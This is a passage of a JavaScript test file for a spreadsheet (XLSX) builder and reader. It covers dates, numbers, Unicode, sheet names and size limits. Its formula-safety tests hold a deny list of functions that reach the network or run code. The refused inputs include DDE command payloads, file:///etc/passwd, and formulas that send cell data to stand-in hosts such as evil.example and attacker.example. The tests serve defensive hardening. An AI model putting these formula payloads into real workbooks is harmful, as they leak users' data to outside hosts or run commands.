  assert.match(z.text("docProps/core.xml"), /<dc:creator>Local LLM Chat<\/dc:creator>/);
});

test("buildXlsx: the same input gives the same bytes", T, () => {
  const src = "## A\nx,1,2026-01-15\n=SUM(B1:B1),\"two\nlines\"";
  assert.ok(buildXlsx(src).equals(buildXlsx(src)));
  assert.ok(buildXlsx(parseSheetsText(src)).equals(buildXlsx(src)), "the text form and its structure are the same workbook");
});

test("buildXlsx: header on and off, widths, wrapped text, sparse rows", T, () => {
  const on = readZip(buildXlsx({ sheets: [{ name: "H", rows: [["Name", "Longer header text"], ["a\nb", "x"]] }] })).text("xl/worksheets/sheet1.xml");
  const off = readZip(buildXlsx({ sheets: [{ name: "H", header: false, rows: [["Name", "Longer header text"], ["a\nb", "x"]] }] })).text("xl/worksheets/sheet1.xml");
  assert.match(on, /<c r="A1" s="4" t="s">/, "header cells are bold");
  assert.match(on, /<pane ySplit="1"/);
  assert.match(on, /<c r="A2" s="1" t="s">/, "a cell with a line break wraps");
  assert.doesNotMatch(off, /<pane/);
  assert.doesNotMatch(off, /<c r="A1" s=/);
  assert.match(off, /<c r="A2" s="1" t="s">/);
  const w = (xml, c) => Number(new RegExp("<col min=\"" + c + "\" max=\"" + c + "\" width=\"([0-9.]+)\"").exec(xml)[1]);
  assert.ok(w(on, 2) > w(on, 1), "a wider text, a wider column");
  assert.ok(w(on, 1) >= 8.43);
  // fit to content with a cap of 60, wide characters count twice
  const wide = readZip(buildXlsx({ sheets: [{ name: "W", header: false, rows: [["x".repeat(200), "日本語日本語日本語日本語日本語", "ab"]] }] })).text("xl/worksheets/sheet1.xml");
  assert.equal(w(wide, 1), 60);
  assert.equal(w(wide, 2), 32, "15 wide characters are 30, plus 2");
  assert.equal(w(wide, 3), 8.43);
  // sparse: only the cells that hold something, at their place
  const sp = readZip(buildXlsx({ sheets: [{ name: "S", rows: [[], [], [null, null, "C3"], [], ["A5", null, null, "D5"]] }] })).text("xl/worksheets/sheet1.xml");
  assert.deepEqual([...sp.matchAll(/<row r="(\d+)"/g)].map((m) => m[1]), ["3", "5"]);
  assert.match(sp, /<dimension ref="A3:D5"\/>/);
  // an empty sheet
  const empty = readZip(buildXlsx({ sheets: [{ name: "E", rows: [] }] })).text("xl/worksheets/sheet1.xml");
  assert.match(empty, /<dimension ref="A1"\/>/);
  assert.match(empty, /<sheetData><\/sheetData>/);
  assert.doesNotMatch(empty, /<pane/);
  assert.doesNotMatch(empty, /<cols>/);
});

test("buildXlsx: dates round trip, with the 1900 quirk exactly as readXlsx inverts it", T, () => {
  const days = ["1900-01-01", "1900-02-28", "1900-03-01", "1904-01-01", "1970-01-01", "2000-02-29", "2026-12-09", "9999-12-31"];
  const serials = [1, 59, 61, 1462, 25569, 36585, 46365, 2958465];
  const buf = buildXlsx({ sheets: [{ name: "D", header: false, rows: [days.map((d) => ({ date: d }))] }] });
  const sheet = readZip(buf).text("xl/worksheets/sheet1.xml");
  serials.forEach((s, i) => assert.match(sheet, new RegExp("<c r=\"" + colName(i + 1) + "1\" s=\"2\"><v>" + s + "</v></c>"), days[i] + " is serial " + s));
  assert.deepEqual(text(buf), ["1: " + days.join("\t")]);
  const times = ["2026-01-15T08:26:51", "2026-01-15T00:00:00", "2026-01-15T23:59:59", "1900-02-28T12:00:00", "1900-03-01T00:00:01", "9999-12-31T23:59:59", "2024-02-29T12:30:00"];
  assert.deepEqual(text(buildXlsx({ sheets: [{ name: "T", header: false, rows: [times.map((d) => ({ date: d }))] }] })), ["1: " + times.join("\t")]);
  // every minute of a day, and every day over the years, comes back as it went in
  const rows = [];
  for (let d = 0; d < 1; d++) for (let m = 0; m < 1440; m += 7) rows.push([{ date: "2026-12-09T" + String(Math.floor(m / 60)).padStart(2, "0") + ":" + String(m % 60).padStart(2, "0") + ":" + String((m * 7) % 60).padStart(2, "0") }]);
  const back = readXlsx(buildXlsx({ sheets: [{ name: "M", header: false, rows }] }), { maxRows: 1000 }).selected[0].lines.map((l) => l.text);
  assert.deepEqual(back, rows.map((r) => r[0].date));
  // errors
  throwsX(() => buildXlsx({ sheets: [{ name: "X", rows: [[{ date: "1899-12-31" }]] }] }), /cell A1.*before 1900-01-01.*apostrophe/);
  throwsX(() => buildXlsx({ sheets: [{ name: "X", rows: [[{ date: "2026-02-30" }]] }] }), /a date must look like/);
  throwsX(() => buildXlsx({ sheets: [{ name: "X", rows: [[{ date: 5 }]] }] }), /a date must look like/);
  throwsX(() => buildXlsx("1850-05-05"), /Sheet "Sheet1", cell A1.*before 1900-01-01/);
});

test("buildXlsx: numbers are written as the shortest text that reads back, and bad ones are refused", T, () => {
  const values = [0, -0, 1, -1, 0.1, 0.1 + 0.2, 1 / 3, 1e-7, 1.5e-7, 1e21, 1e300, -1e-300, 123456789012345680000, 2 ** 53, 5e-308, 2.2250738585072014e-308, 1.7976931348623157e308];
  const buf = buildXlsx({ sheets: [{ name: "N", header: false, rows: [values] }] });
  const sheet = readZip(buf).text("xl/worksheets/sheet1.xml");
  const written = [...sheet.matchAll(/<c r="[A-Z]+1"><v>([^<]*)<\/v><\/c>/g)].map((m) => m[1]);
  assert.equal(written.length, values.length);
  values.forEach((v, i) => assert.equal(Number(written[i]), v === 0 ? 0 : v, "the text " + written[i] + " reads back as " + v));
  assert.equal(written[1], "0", "negative zero is written as 0");
  assert.equal(written[0], "0");
  assert.equal(written[3], "-1");
  assert.equal(written[5], "0.30000000000000004");
  assert.match(written[10], /^1E\+300$/);
  assert.match(written[9], /^1E\+21$/);
  for (const bad of [NaN, Infinity, -Infinity]) throwsX(() => buildXlsx({ sheets: [{ name: "N", rows: [[bad]] }] }), /cell A1.*not a number/);
  // Excel reads a number this close to zero as 0 (checked), so it is refused rather than lost
  for (const bad of [5e-324, 1e-310, 2.2250738585072009e-308]) throwsX(() => buildXlsx({ sheets: [{ name: "N", rows: [[bad]] }] }), /too close to zero/);
});

// ---------- writing: characters ----------

test("characters: Unicode, spaces, line breaks and tabs round trip; what XML cannot hold is dropped", T, () => {
  const samples = ["שלום עולם", "日本語のテキスト", "😀👍🏽🇮🇱", "e\u0301 n\u0303 a\u030a", "  leading", "trailing  ", " both ", "a\nb\nc", "a\tb", "a  b", "<a href=\"x\">&amp; 'q' & <b></a>", "Ünïcödé ✓", "_x0041_", "_x005F_x0041_", "x_x000D_y", "_x", "__x0041__", "\u00a0nbsp\u00a0"];
  const buf = buildXlsx({ sheets: [{ name: "C", header: false, rows: samples.map((s) => [s]) }] });
  const got = readXlsx(buf).selected[0].lines.map((l) => l.text);
  assert.deepEqual(got, samples.map((s) => s.replace(/\n/g, "\\n").replace(/\t/g, "\\t")));
  const z = readZip(buf);
  assert.match(z.text("xl/sharedStrings.xml"), /<t xml:space="preserve">  leading<\/t>/);
  assert.match(z.text("xl/sharedStrings.xml"), /<t xml:space="preserve">trailing  <\/t>/);
  assert.doesNotMatch(z.text("xl/sharedStrings.xml"), /<t>a b<\/t>/);
  // characters XML 1.0 cannot hold go; the rest of the text stays, and the part still parses
  const dirty = "a\u0000b\u0001c\u0008d\u000be\u000cf\u001fg\ufffeh\uffffi\ud800j\udc00k\u0085l\u2028m";
  const clean = buildXlsx({ sheets: [{ name: "D", header: false, rows: [[dirty]] }] });
  X.parse(readZip(clean).text("xl/sharedStrings.xml"));
  X.parse(readZip(clean).text("xl/worksheets/sheet1.xml"));
  assert.deepEqual(text(clean), ["1: abcdefghijk\u0085l\u2028m"]);
  assert.deepEqual(text(buildXlsx("a\u0000b,c\u0001")), ["1: ab\tc"]);
  // a carriage return becomes a line feed
  assert.deepEqual(text(buildXlsx({ sheets: [{ name: "R", header: false, rows: [["a\r\nb\rc"]] }] })), ["1: a\\nb\\nc"]);
});

test("characters: a string of the longest length is fine, one longer is refused", T, () => {
  const max = "x".repeat(LIMITS.cellChars);
  assert.equal(LIMITS.cellChars, 32767);
  const ok = readXlsx(buildXlsx({ sheets: [{ name: "L", header: false, rows: [[max]] }] }));
  assert.equal(ok.selected[0].lines[0].text.length, 32767);
  assert.equal(ok.selected[0].truncated, null);
  throwsX(() => buildXlsx({ sheets: [{ name: "L", rows: [["ok", max + "y"]] }] }), /Sheet "L", cell B1: the text is 32768 characters; a cell holds at most 32767/);
  throwsX(() => buildXlsx(",".repeat(3) + "\"" + max + "yy\""), /cell D1.*32769/);
  // line breaks count after they are normalised, and dropped characters do not count
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "L", rows: [[max.slice(2) + "\r\n"]] }] }));
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "L", rows: [[max + "\u0000\u0001"]] }] }));
  // the reader cuts a longer cell from another generator, with a note
  const long = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\" t=\"inlineStr\"><is><t>" + "y".repeat(40000) + "</t></is></c></row>" }]);
  const res = readXlsx(long);
  assert.equal(res.selected[0].lines[0].text.length, 32767);
  assert.ok(res.notes.some((n) => /more than 32767 characters/.test(n)));
});

test("characters: a reader sees control characters in other generators' text as nothing", T, () => {
  const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\" t=\"inlineStr\"><is><t>a_x0007_b_x000B_c\u0001d</t></is></c></row>" }]);
  assert.deepEqual(text(buf), ["1: abcd"]);
});

// ---------- writing: names, limits, hardening ----------

test("sheet names: what is allowed (checked in Excel) and what is refused", T, () => {
  const ok = ["Résumé & Co", "0123456789012345678901234567890", "a'b", "גיליון נתונים", "📊 Data", "A1", "R1C1", "TRUE", "Hyperlink data", " padded ", "a.b-c_d (1)", "売上データ", "📊".repeat(15) + "x", "R&D <2026> \"q\"", "_x0041_ s", "History2", "Historical"];
  for (const name of ok) {
    const res = readXlsx(buildXlsx({ sheets: [{ name, rows: [["x"]] }] }));
    assert.equal(res.sheets[0].name, name);
  }
  const bad = [["", /no name|1 to 31/], ["x".repeat(32), /32 characters and Excel allows 31/], ["📊".repeat(16), /32 characters/], ["a[b", /cannot contain/], ["a]b", /cannot contain/], ["a:b", /cannot contain/], ["a*b", /cannot contain/],
    ["a?b", /cannot contain/], ["a/b", /cannot contain/], ["a\\b", /cannot contain/], ["'abc", /apostrophe/], ["abc'", /apostrophe/], ["History", /History.*keeps for itself/], ["history", /History/], ["HISTORY", /History/], ["   ", /only spaces/]];
  for (const [name, re] of bad) throwsX(() => buildXlsx({ sheets: [{ name, rows: [] }] }), re);
  throwsX(() => buildXlsx({ sheets: [{ name: "Data", rows: [] }, { name: "data", rows: [] }] }), /Two sheets are called "data"/);
  throwsX(() => buildXlsx({ sheets: [{ name: "É", rows: [] }, { name: "é", rows: [] }] }), /Two sheets are called/);
  throwsX(() => buildXlsx("## Data\n1\n## DATA\n2"), /Two sheets are called/);
  throwsX(() => buildXlsx("lead\n## Sheet1\n2"), /Two sheets are called "Sheet1"/);
  throwsX(() => buildXlsx({ sheets: [{ name: 5, rows: [] }] }), /name must be text/);
  assert.equal(readXlsx(buildXlsx({ sheets: [{ rows: [["x"]] }, { name: null, rows: [["y"]] }] })).sheets.map((s) => s.name).join(","), "Sheet1,Sheet2");
  // control characters in a name are dropped before it is judged
  assert.equal(readXlsx(buildXlsx({ sheets: [{ name: "a\u0000b\tc", rows: [] }] })).sheets[0].name, "ab c");
});

test("limits: sheets, rows, columns, cells, formula length, each with a message", T, () => {
  assert.equal(LIMITS.sheets, 100);
  assert.equal(LIMITS.rows, 100000);
  assert.equal(LIMITS.cols, 256);
  assert.equal(LIMITS.cells, 1000000);
  assert.equal(LIMITS.formulaChars, 8192);
  const hundred = Array.from({ length: 100 }, (x, i) => ({ name: "S" + i, rows: [[i]] }));
  assert.equal(readXlsx(buildXlsx({ sheets: hundred })).sheets.length, 100);
  throwsX(() => buildXlsx({ sheets: hundred.concat([{ name: "S100", rows: [] }]) }), /at most 100 sheets.*101/);
  throwsX(() => buildXlsx({ sheets: [] }), /no sheets/);
  const rowsOk = Array.from({ length: 100000 }, (x, i) => [i]);
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "R", rows: rowsOk }] }));
  throwsX(() => buildXlsx({ sheets: [{ name: "R", rows: rowsOk.concat([[1]]) }] }), /Sheet "R" has 100001 rows.*at most 100000/);
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "R", rows: rowsOk.concat([[], [null], [""]]) }] }), "trailing empty rows do not count");
  throwsX(() => buildXlsx({ sheets: [{ name: "R", rows: new Array(1e9) }] }), /1000000000 rows/);
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "C", rows: [Array.from({ length: 256 }, (x, i) => i)] }] }));
  throwsX(() => buildXlsx({ sheets: [{ name: "C", rows: [[1], Array.from({ length: 257 }, (x, i) => i)] }] }), /Sheet "C", row 2 has 257 columns.*at most 256/);
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "C", rows: [[1, ...new Array(300).fill(null)]] }] }), "trailing empty cells do not count");
  // 1,000,000 cells in all
  const block = (n) => Array.from({ length: n / 100 }, () => new Array(100).fill(1));
  const t0 = Date.now();
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: block(600000) }, { name: "B", rows: block(500000) }] }), /at most 1000000 cells/);
  assert.ok(Date.now() - t0 < 5000);
  const f = (n) => ({ formula: "1+" + "1".repeat(n - 2) });
  assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "F", rows: [[f(8192)]] }] }));
  throwsX(() => buildXlsx({ sheets: [{ name: "F", rows: [[f(8193)]] }] }), /cell A1: the formula is 8193 characters; a formula holds at most 8192/);
});

test("structure input is checked: shapes, header, rows", T, () => {
  for (const bad of [null, undefined, 5, [], {}, { sheets: "x" }, { sheets: {} }]) throwsX(() => buildXlsx(bad), /workbook must be/);
  throwsX(() => buildXlsx({ sheets: [null] }), /Sheet 1 must be an object/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A" }] }), /needs rows/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: "x" }] }), /needs rows/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: ["x"] }] }), /row 1 must be a list of cells/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: [[1], {}] }] }), /row 2 must be a list/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", header: "yes", rows: [] }] }), /header must be true or false/);
  for (const bad of [{}, { a: 1 }, [1], () => 1, Symbol("x"), 10n, { date: "2026-01-15", formula: "A1" }]) {
    throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: [[1, bad]] }] }), /cell B1/);
  }
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: [[{ formula: "" }]] }] }), /formula is empty/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: [[{ formula: "=" }]] }] }), /formula is empty/);
  throwsX(() => buildXlsx({ sheets: [{ name: "A", rows: [[{ formula: 5 }]] }] }), /formula must be text/);
  // holes in a row or in the rows are empty
  const holes = [];
  holes[2] = ["x"];
  const sparse = [];
  sparse[1] = "y";
  assert.deepEqual(text(buildXlsx({ sheets: [{ name: "H", header: false, rows: [holes[0], undefined, holes[2], [sparse[0], sparse[1]]] }] })), ["3: x", "4: \ty"]);
  // hostile property names in the input do nothing
  const evil = JSON.parse("{\"sheets\":[{\"name\":\"E\",\"rows\":[[{\"__proto__\":{\"date\":\"2026-01-15\"}}]]}]}");
  throwsX(() => buildXlsx(evil), /cell A1/);
  assert.equal({}.date, undefined);
});

// ---------- writing: formulas ----------

const refused = (f) => throwsX(() => buildXlsx({ sheets: [{ name: "F", rows: [[{ formula: f }]] }] }), /formula is not allowed.*Ask the user to type that formula into the spreadsheet by hand/);
const allowed = (f) => assert.doesNotThrow(() => buildXlsx({ sheets: [{ name: "F", rows: [[{ formula: f }]] }] }), f);

test("formula safety: calls that phone home or run something are refused, any way they are written", T, () => {
  for (const fn of ["WEBSERVICE", "HYPERLINK", "IMAGE", "STOCKHISTORY", "COPILOT", "TRANSLATE", "DETECTLANGUAGE", "CUBEVALUE", "CUBEMEMBER", "CUBEMEMBERPROPERTY",
    "CUBERANKEDMEMBER", "CUBESET", "CUBESETCOUNT", "CUBEKPIMEMBER", "CALL", "REGISTER", "REGISTER.ID", "EXEC", "RTD", "SQL.REQUEST"]) {
    refused(fn + "(\"x\")");
    refused(fn.toLowerCase() + "(\"x\")");
    refused(fn[0] + fn.slice(1).toLowerCase() + "(1)");
    refused("_xlfn." + fn + "(\"x\")");
    refused("_xlws." + fn + "(\"x\")");
    refused("_XLFN._xlws." + fn + "(\"x\")");
    refused(fn + " (\"x\")");
    refused(fn + "\t(\"x\")");
    refused(fn + "\n(\"x\")");
    refused("1+" + fn + "(\"x\")");
    refused("IF(A1," + fn + "(\"x\"),0)");
    refused("@" + fn + "(\"x\")");
    refused("\"ok\"&" + fn + "(\"x\")");
  }
  refused("HYPERLINK(\"http://evil.example/\"&A1,\"click\")");
  refused("WEBSERVICE(\"http://evil.example/?d=\"&ENCODEURL(A1))");
  refused("cmd|'/c calc'!A1");
  refused("DDE|topic!item");
  refused("'cmd'|'/c calc'!A1");
  refused("1+cmd | topic !A1");
  refused("[1]Sheet1!A1");
  refused("'C:\\path\\[book.xlsx]Sheet'!A1");
  refused("'[book.xlsx]Sheet'!A1");
  refused("SUM([2]Sheet1!A1:A3)");
  refused("[book.xlsx]Sheet!A1");
  refused("file:///etc/passwd");
  refused("FILE:x");
  refused("'http://evil.example/[x.xlsx]S'!A1");
  refused("1+http://x");
  refused("HTTPS://x");
  refused("ftp://x");
  refused("\\\\server\\share\\file");
  refused("SUM(\\\\server\\x)");
  throwsX(() => buildXlsx("=HYPERLINK(\"http://x\",\"y\")\tz"), /Sheet "Sheet1", cell A1: the formula is not allowed because it calls HYPERLINK\(\)/);
  throwsX(() => buildXlsx("a,b\n1,=WEBSERVICE(\"u\")"), /cell B2/);
  // a refused formula is refused even when a text before it looks harmless
  refused("\"safe\" & HYPERLINK(\"x\")");
  refused("\"a\"\"b\" & EXEC(1)");
  throwsX(() => buildXlsx({ sheets: [{ name: "F", rows: [[{ formula: "\"unclosed" }]] }] }), /never closed/);
  throwsX(() => buildXlsx({ sheets: [{ name: "F", rows: [[{ formula: "'unclosed!A1" }]] }] }), /never closed/);
});

test("formula safety: near misses that must pass", T, () => {
  allowed("\"http://x\"");
  allowed("\"https://example.org/?q=1\"&A1");
  allowed("\"file:///etc\"");
  allowed("\"\\\\server\\share\"");
  allowed("\"HYPERLINK(1)\"");
  allowed("\"a|b\"");
  allowed("\"[1]Sheet1!A1\"");
  allowed("\"say \"\"WEBSERVICE(x)\"\" now\"");
  allowed("'Hyperlink data'!A1");
  allowed("'Sheet with HYPERLINK in it'!A1");
  allowed("Hyperlink!A1");
  allowed("RECALL(1)");
  allowed("MYCALL(1)");
  allowed("EXECUTE(1)");
  allowed("CALL_ME(1)");
  allowed("Foo.CALL(1)");
  allowed("MyHYPERLINK(1)");
  allowed("REGISTERED(1)");
  allowed("HYPERLINKS");
  allowed("HYPERLINK");
  allowed("A1&\" HYPERLINK( \"");
  allowed("INDIRECT(\"A\"&ROW())");
  allowed("FILTERXML(\"<a>1</a>\",\"//a\")");
  allowed("SUM(A1:A3)+IF(B1>0,\"yes\",\"no\")");
  allowed("'Résumé & Co'!B3*2");
  allowed("profile");
  allowed("MyFile:A1");
  allowed("A1:B2");
  allowed("MyIMAGE(1)");
  allowed("Foo.IMAGE(1)");
  allowed("IMAGES");
  allowed("\"IMAGE(1)\"");
  allowed("1<>2");
  allowed("{1,2;3,4}");
  allowed("A1&\"|\"&B1");
  allowed("'a''b'!A1");
  allowed("T.INV(0.5,2)");
});

// A sheet name may hold a double quote, so a text in quotes and a 'sheet name' must be told apart
// the way Excel does: the first quote in 'a"b' is not the start of a text.
const oneSheet = (name, f) => buildXlsx({ sheets: [{ name, rows: [[{ formula: f }]] }] });
const refusedOn = (name, f, re) => throwsX(() => oneSheet(name, f), re || /formula is not allowed.*Ask the user to type that formula into the spreadsheet by hand/);

test("formula safety: a double quote inside a quoted sheet name does not hide the rest of the formula", T, () => {
  const q = "a\"b";
  const nm = "'a\"b'!A1";
  refusedOn(q, nm + "&_xlfn.WEBSERVICE(B1)&" + nm, /calls WEBSERVICE\(\)/);
  refusedOn(q, nm + "&HYPERLINK(B1)&" + nm, /calls HYPERLINK\(\)/);
  refusedOn(q, nm + "&_xlfn.IMAGE(B1)&" + nm, /calls IMAGE\(\)/);
  refusedOn(q, nm + "&'[x.xlsx]S'!A1&" + nm, /another workbook/);
  refusedOn(q, nm + "&cmd|'/c calc'!A1&" + nm, /DDE link/);
  refusedOn(q, nm + "&\\\\srv\\s&" + nm, /network path/);
  refusedOn(q, nm + "&file:x&" + nm, /web or file address/);
  // a refused call is refused wherever the sheet name with the quote stands
  refusedOn(q, "WEBSERVICE(B1)&" + nm, /calls WEBSERVICE\(\)/);
  refusedOn("O\"Brien", "'O\"Brien'!A1&WEBSERVICE(\"x\")", /calls WEBSERVICE\(\)/);
  // and a formula that only refers to such a sheet is fine (it used to be refused as an unclosed text)
  assert.doesNotThrow(() => oneSheet(q, nm + "*2"));
  assert.doesNotThrow(() => oneSheet("O\"Brien", "SUM('O\"Brien'!A1:B2)+\"x\"&'O\"Brien'!C1"));
  assert.doesNotThrow(() => oneSheet("it's", "'it''s'!A1+IF(A1=\"a\"\"b\",1,2)"));
  assert.doesNotThrow(() => oneSheet(q, "\"say 'hi'\"&" + nm));
  // a call whose name is inside a sheet name, or inside a text, is only data
  assert.doesNotThrow(() => oneSheet("WEBSERVICE(x)", "'WEBSERVICE(x)'!A1"));
  // quotes that Excel could not read are refused with a message about the quote
  throwsX(() => oneSheet("F", "'a\"b!A1"), /never closed/);
  throwsX(() => oneSheet("F", "A1&\"b"), /text in quotes that is never closed/);
  throwsX(() => oneSheet("F", "A1'x'!B1"), /apostrophe that is not part of a quoted sheet name/);
  throwsX(() => oneSheet("F", "\"a\"'x'!B1"), /apostrophe that is not part of a quoted sheet name/);
  assert.doesNotThrow(() => oneSheet("F", "A1+'x y'!B1:'x y'!C2"));
});

test("formula safety: IMAGE and the other functions that fetch from the network are refused", T, () => {
  refused("_xlfn.IMAGE(\"https://attacker.example/p.png?d=\"&A1)");
  refused("IMAGE(\"https://attacker.example/p.png\")");
  refused("_xlfn.IMAGE(CONCAT(\"https://attacker.example/\",A1))");
  refused("_xlfn.IMAGE(_xlfn.CONCAT(\"https://attacker.example/\",A1))");
  refused("IF(A1>1,_xlfn.IMAGE(B1),\"\")");
  refused("STOCKHISTORY(\"MSFT\",TODAY()-30)");
  refused("_xlfn.COPILOT(\"summarize\",A1:A9)");
  refused("CUBEVALUE(\"conn\",\"[m].[x]\")");
  refused("_xlfn.TRANSLATE(A1,\"en\",\"he\")");
  throwsX(() => buildXlsx("a,b\n1,=IMAGE(\"https://x/p.png\")"), /cell B2.*calls IMAGE\(\)/);
  throwsX(() => buildXlsx("=IMAGE(\"https://x/p.png\")\tz"), /cell A1.*calls IMAGE\(\)/);
});

test("formula safety: a denied function passed by name (_xleta.NAME) is refused like a call (F074)", T, () => {
  // BYROW(A1:A9,WEBSERVICE) is stored in a file as _xleta.WEBSERVICE, with no ( after it, and Excel
  // calls it when the file is opened (checked: a fake server on 127.0.0.1 got the request).
  refused("MAP(B1:B1,_xleta.WEBSERVICE)");
  refused("LET(f,_xleta.WEBSERVICE,f(B1))");
  refused("BYROW(B1:B1,_xleta._xlfn.IMAGE)");
  refused("MAP(B1:B1,_XLETA.rtd)");
  refused("MAP(B1:B1,_XLETA.webservice )");
  refused("LAMBDA(g,g(B1))(_xleta.WEBSERVICE)");
  for (const fn of ["WEBSERVICE", "HYPERLINK", "IMAGE", "STOCKHISTORY", "COPILOT", "TRANSLATE", "DETECTLANGUAGE", "CUBEVALUE", "CUBEMEMBER", "CUBEMEMBERPROPERTY",
    "CUBERANKEDMEMBER", "CUBESET", "CUBESETCOUNT", "CUBEKPIMEMBER", "CALL", "REGISTER", "REGISTER.ID", "EXEC", "RTD", "SQL.REQUEST"]) {
    for (const eta of ["_xleta.", "_XLETA.", "_xleta._xlfn.", "_xleta._xlws.", "_xlfn._xleta.", "_xlpm._xleta._xlfn."]) {
      refused("MAP(B1:B1," + eta + fn + ")");
      refused("BYROW(B1:B1," + eta + fn.toLowerCase() + " )");
      refused("BYCOL(B1:B1," + eta + fn + "\n)");
      refused("LET(f," + eta + fn + ",f(B1))");
      refused("LET(" + eta + fn + ",1,2)");
      refused("REDUCE(0,B1:B3," + eta + fn + ")");
      refused("SCAN(0,B1:B3," + eta + fn + ")");
      refused("MAKEARRAY(2,2," + eta + fn + ")");
      refused("ISOMITTED(" + eta + fn + ")");
      refused("LAMBDA(g,g(B1))(" + eta + fn + ")");
      refused("{" + eta + fn + "}");
      refused("Sheet1!" + eta + fn);
      refused("@" + eta + fn);
      refused("1+\t" + eta + fn);
    }
  }
  throwsX(() => oneSheet("F", "MAP(B1:B1,_xleta.WEBSERVICE)"), /passes WEBSERVICE to another function by name/);
  throwsX(() => buildXlsx("note,url\nx,http://attacker.example/?d=secret\n=BYROW(B2:B2,_xleta.WEBSERVICE)"), /cell A3.*passes WEBSERVICE to another function by name/);
  throwsX(() => buildXlsx("a,b\n1,=MAP(A2:A2,_xleta.IMAGE)"), /cell B2.*passes IMAGE to another function by name/);
  // not refused: a function that is harmless, a longer name, a name in a text or a sheet name, and a
  // denied word that is a column (RTD:RTD) or a sheet (Hyperlink!A1) with no _xleta. before it
  allowed("MAP(A1:A3,_xleta.ABS)");
  allowed("MAP(B1:B1,_xleta.SUM)");
  allowed("MAP(B1:B1,_xleta.WEBSERVICEX)");
  allowed("MAP(B1:B1,_xleta.WEBSERVICE.X)");
  allowed("MAP(B1:B1,x_xleta.WEBSERVICE)");
  allowed("SUM(RTD:RTE)");
  allowed("SUM(A:RTD)");
  allowed("SUM(RTD:RTD)");
  allowed("Hyperlink!A1");
  allowed("A1&\"_xleta.WEBSERVICE\"");
  allowed("'_xleta.WEBSERVICE'!A1");
});

test("formula syntax: a formula Excel could not read is refused with a message, one that it can read is written", T, () => {
  const invalid = (f, re) => throwsX(() => oneSheet("F", f), re || /the formula is not valid/);
  invalid("SUM(A1:A3", /a \( is never closed/);
  invalid("((A1)", /a \( is never closed/);
  invalid("SUM(A1:A3))", /a \) has nothing before it to close/);
  invalid("SUM(A1;A2)", /; stands outside \{array constants\}/);
  invalid("A1+", /ends with an operator/);
  invalid("A1&", /ends with an operator/);
  invalid("A1=", /ends with an operator/);
  invalid("A1>", /ends with an operator/);
  invalid("1+*2", /operator \* has no value before it/);
  invalid("*2", /operator \* has no value before it/);
  invalid("A1==2", /operator = has no value before it/);
  invalid("SUM(1+)", /operator stands right before a \)/);
  invalid("SUM(1+,2)", /operator stands right before a comma/);
  invalid("A1,B1", /comma stands outside any parentheses/);
  invalid("{1,2", /a \{ is never closed/);
  invalid("A1}", /nothing before it to close/);
  // what Excel accepts
  for (const f of ["SUM()", "SUM(,)", "IF(A1,,2)", "IF(A1,1,)", "-A1", "--A1", "+A1", "A1^-2", "A1*-B1", "1E+5", "1E-5", "A1<>B1", "A1>=1", "A1<=1", "A1<B1", "A1&B1&\"x\"",
    "{1,2;3,4}", "SUM({1,2,3})", "A1%", "#REF!", "IFERROR(A1,#N/A)", "IFERROR(A1,#DIV/0!)", "LAMBDA(x,x+1)(2)", "A:A", "$A:$A", "1:3", "'Sheet 1'!A1:B2", "Sheet1!A1",
    "SUM((A1:A3,B1:B3))", "NOW()", "TRUE", "NOT(A1)", "A1 B1", "A1:B2 B1:C3", "@A1", "(A1)+(B1)", "INDEX(A1:C3,0,1):INDEX(A1:C3,1,1)", "\"\"", "\"a\"&\"b\"", "2^2^3",
    "IF(A1>0,\"yes\",\"no\")", "ROUND(A1,2)", "VLOOKUP(A1,B1:C9,2,FALSE)", "SUMPRODUCT((A1:A3>1)*(B1:B3))", "Ünï!A1+1"]) {
    assert.doesNotThrow(() => oneSheet("F", f), f);
  }
  // refused for what they call even when they are also badly formed
  throwsX(() => oneSheet("F", "WEBSERVICE(\"x\")+"), /calls WEBSERVICE/);
});

// Every formula in the two lists below was put in a workbook and opened in Excel 365 (Workbooks.Open):
// each refused one made Excel fail to open the file (the repair prompt), except that SUM (A1:A2)
// opens as a #NAME? cell; each written one opened and was calculated.
test("formula syntax: what Excel could not open is refused with a message, what it opens is written (F065, F074)", T, () => {
  const many = (n, f) => Array.from({ length: n }, (_, i) => f(i)).join(",");
  const refusals = [
    [/single quotes that is not followed by !/, ["IF(A1>1,'big','small')", "'a'", "1+'a'", "'Sheet1'A1", "'Sheet1'", "SUM(A1:A3)&'%'"]],
    [/apostrophe that is not part of a quoted sheet name/, ["{1,2}'S'!A1", "5%'S'!A1", "A1#'S'!B1"]],
    [/!= is not an operator/, ["A1!=B1", "Sheet1!=1"]],
    [/! after a sheet name has no cell or range after it/, ["A1!<B1", "A1!>B1", "Sheet1!", "SUM(Sheet1!)", "'S'!", "A1!", "5!", "2024Data!", "SUM(2024Data!)", "2024A:2024B!"]],
    [/more than 255 arguments/, ["SUM(" + many(256, () => "1") + ")"]],
    [/followed right away by/, ["1SUM(1,2)", "#N/ASUM(1,2)", "SUM(1,2)A1", "SUM(1,2)1", "(1)2", "{1,2}A1", "\"a\"b", "\"a\"1", "SUM(1,2).", "5(2)", "\"a\"(1)", "1E5A", "1EX", "1.5.3",
      // a sheet that starts with a digit is a name only when its ! follows (2024Data!A1, written below)
      "2024Data", "1SUM(1,2)!A1", ".5Data!A1", "2E+5Data!A1", "2024A:!A1", "2024A:.5Data!A1", "2024A:2024B", "2024Data:A1", "2024Data(A1)!B1"]],
    [/nothing inside a pair of parentheses/, ["()", "IF(A1,(),2)"]],
    [/operator : has no cell reference before it/, [":A1", "SUM(:A1)"]],
